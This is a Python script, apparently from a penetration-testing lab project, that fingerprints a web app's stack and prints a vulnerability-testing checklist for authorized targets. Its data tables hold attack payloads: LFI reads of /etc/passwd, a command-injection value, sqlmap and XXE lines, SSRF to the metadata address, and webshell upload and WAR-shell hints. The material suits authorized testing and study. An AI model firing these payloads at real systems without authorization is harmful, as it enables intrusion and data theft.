#!/usr/bin/env python3
"""Gauntlet web checklist — fingerprint a web app's tech/CMS and print the web-vuln
testing playbook (roadmap Phase 2.2 + 4.1) with {url} filled in. Turns "there's a
website" into "it's WordPress+PHP; here's wpscan and the LFI/SQLi/SSTI tests to try".

It prints tests for YOU to run on an AUTHORIZED target (docs/SCOPE.md). `--fetch` does
ONE GET to read the server headers + homepage for fingerprinting; nothing else touches
the target.

Usage:
  python3 engage/webcheck.py --url http://10.10.0.11/           # generic checklist
  python3 engage/webcheck.py --fetch http://10.10.0.11/         # + live fingerprint
"""
from __future__ import annotations

import argparse
import sys
import urllib.request

# (tech name, predicate(headers, body), tailored hint)
SIGNATURES = [
    ("WordPress", lambda h, b: "wp-content" in b or "wp-json" in b,
     "wpscan --url {url} --enumerate u,vp,vt   # users, vuln plugins/themes"),
    ("Joomla", lambda h, b: "com_content" in b or "/administrator/" in b or "Joomla" in b,
     "joomscan --url {url}"),
    ("Drupal", lambda h, b: "Drupal" in b or "sites/default/files" in b,
     "droopescan scan drupal -u {url}"),
    ("PHP", lambda h, b: "php" in h.get("x-powered-by", "").lower() or ".php" in b,
     "PHP -> test LFI (?page=/etc/passwd), php://filter, log poisoning -> RCE"),
    ("ASP.NET", lambda h, b: "asp.net" in h.get("x-powered-by", "").lower() or "__VIEWSTATE" in b,
     "test ViewState, .aspx upload, default handlers"),
    ("Tomcat", lambda h, b: "tomcat" in h.get("server", "").lower() or "/manager/html" in b,
     "default creds -> /manager/html -> deploy a WAR shell"),
    ("Flask/Werkzeug (Python)", lambda h, b: "werkzeug" in h.get("server", "").lower()
     or "python" in h.get("server", "").lower(),
     "Jinja2 -> test SSTI {{7*7}} in any reflected input; if DEBUG=on, Werkzeug console at /console (PIN)"),
    ("Express/Node", lambda h, b: "express" in h.get("x-powered-by", "").lower(),
     "Node -> prototype pollution, SSTI (if templated), path traversal"),
    ("Apache", lambda h, b: "apache" in h.get("server", "").lower(), ""),
    ("nginx", lambda h, b: "nginx" in h.get("server", "").lower(), ""),
    ("IIS", lambda h, b: "iis" in h.get("server", "").lower(), ""),
]

CHECKLIST = [
    ("Map it", ["curl -si {url} ; curl -s {url}robots.txt {url}sitemap.xml",
                "view source: comments, JS files, hidden paths, API routes"]),
    ("Content discovery", ["gobuster dir -u {url} -w /usr/share/wordlists/dirb/common.txt -x php,txt,html,bak",
                           "ffuf -u {url}FUZZ -w raft-medium-directories.txt -fc 404"]),
    ("LFI / path traversal", ["curl \"{url}?page=/etc/passwd\"",
                              "{url}?page=php://filter/convert.base64-encode/resource=config.php"]),
    ("SQL injection", ["add ' to a param; watch for SQL errors / changed responses",
                       "sqlmap -u \"{url}?id=1\" --batch --dbs"]),
    ("Command injection", ["{url}?host=127.0.0.1;id    (break with ; | & `` $())",
                           "blind: ;sleep 5  or an OOB (interactsh) callback"]),
    ("SSTI", ["inject {{7*7}} or ${7*7}; 49 rendered = template injection (often RCE)"]),
    ("XSS", ["reflect a benign marker that RENDERS as HTML; check stored inputs too"]),
    ("IDOR / BOLA", ["swap your object id for another user's with YOUR session",
                     "200 + their data = no ownership check"]),
    ("SSRF", ["point a url param at your interactsh/collaborator; try 127.0.0.1 and 169.254.169.254"]),
    ("XXE", ["if it parses XML: <!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>"]),
    ("File upload", ["shell.php.jpg, shell.pHp, double ext, Content-Type bypass -> webshell"]),
    ("Auth / JWT", ["jwt_tool <jwt>: alg:none, RS256->HS256 confusion, crack weak HS256 secret"]),
]


def fetch(url: str, timeout: int = 15) -> tuple[dict, str]:
    req = urllib.request.Request(url, headers={"User-Agent": "gauntlet-bench/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            headers = {k.lower(): v for k, v in r.headers.items()}
            body = r.read(200_000).decode("utf-8", "replace")
            return headers, body
    except Exception as e:                                   # noqa: BLE001
        sys.exit(f"fetch failed for {url}: {e}")


def fingerprint(headers: dict, body: str) -> list[tuple[str, str]]:
    h = {k.lower(): v for k, v in headers.items()}
    return [(name, hint) for name, pred, hint in SIGNATURES if pred(h, body or "")]


def render(url: str, tech: list[tuple[str, str]] | None = None) -> str:
    out = [f"# Web checklist — {url}", "",
           "> Authorized target only; run these yourself. Roadmap Phase 2.2 + 4.1.", ""]
    if tech is not None:
        out.append("## Fingerprint")
        if tech:
            for name, hint in tech:
                out.append(f"- **{name}**" + (f" — `{hint.replace('{url}', url)}`" if hint else ""))
        else:
            out.append("- (nothing matched the signatures — check the raw headers/source)")
        out.append("")
    out.append("## Test playbook")
    for title, items in CHECKLIST:
        out.append(f"### {title}")
        out += [f"    {it.replace('{url}', url)}" for it in items]
        out.append("")
    return "\n".join(out) + "\n"


def main() -> int:
    p = argparse.ArgumentParser(description="Gauntlet web checklist (authorized use only)")
    g = p.add_mutually_exclusive_group(required=True)
    g.add_argument("--url", help="print the checklist for this url (no requests)")
    g.add_argument("--fetch", metavar="URL", help="GET the url once to fingerprint, then checklist")
    args = p.parse_args()
    if args.fetch:
        print(f"[webcheck] GET {args.fetch} — authorized only (docs/SCOPE.md)", file=sys.stderr)
        headers, body = fetch(args.fetch)
        print(render(args.fetch, fingerprint(headers, body)))
    else:
        print(render(args.url))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
